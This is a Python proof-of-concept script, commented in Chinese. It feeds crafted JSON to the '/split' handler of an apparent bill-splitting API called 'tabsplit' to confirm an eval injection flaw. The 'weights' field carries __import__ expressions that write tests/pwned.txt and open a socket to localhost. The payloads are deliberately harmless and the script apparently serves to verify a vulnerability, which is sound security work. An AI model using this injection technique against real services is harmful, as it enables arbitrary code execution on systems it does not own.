"""b9_payload.py：把一個惡意請求直接餵給 tabsplit.api.Handler（不開 socket），看 B9 的 eval 能做到什麼。

用法：python b9_payload.py <port>    （在工作區根目錄執行；PYTHONPATH 要含 src）
payload 的權重算式會：一、在 tests/ 寫一個檔；二、連到 127.0.0.1:<port>。兩件事都不碰家目錄、不連外網。
"""

import io
import json
import sys

from tabsplit.api import Handler

PORT = int(sys.argv[1])
PAYLOADS = {
    "寫 tests/": "(__import__('pathlib').Path('tests/pwned.txt').write_text('x'), 1)[1]",
    "連本機網路": f"(__import__('socket').create_connection(('127.0.0.1', {PORT}), 2).close(), 1)[1]",
}

for label, expr in PAYLOADS.items():
    body = json.dumps({"amount": "10.00", "currency": "USD", "weights": {"alice": expr, "bob": "1"}}).encode()
    h = Handler.__new__(Handler)  # 跳過 BaseHTTPRequestHandler.__init__（它會去讀 socket）
    h.path, h.rfile, h.wfile = "/split", io.BytesIO(body), io.BytesIO()
    h.headers = {"Content-Length": str(len(body))}
    h.request_version, h.requestline, h.command, h.client_address = "HTTP/1.1", "POST /split HTTP/1.1", "POST", ("test", 0)
    h.log_message = lambda *a: None
    try:
        h.do_POST()
        reply = h.wfile.getvalue().split(b"\r\n\r\n", 1)[-1].decode()
        print(f"[b9] OK       {label}：回應 {reply}")
    except Exception as e:  # noqa: BLE001
        print(f"[b9] BLOCKED  {label}：{type(e).__name__}: {e.args[-1] if e.args else ''}")
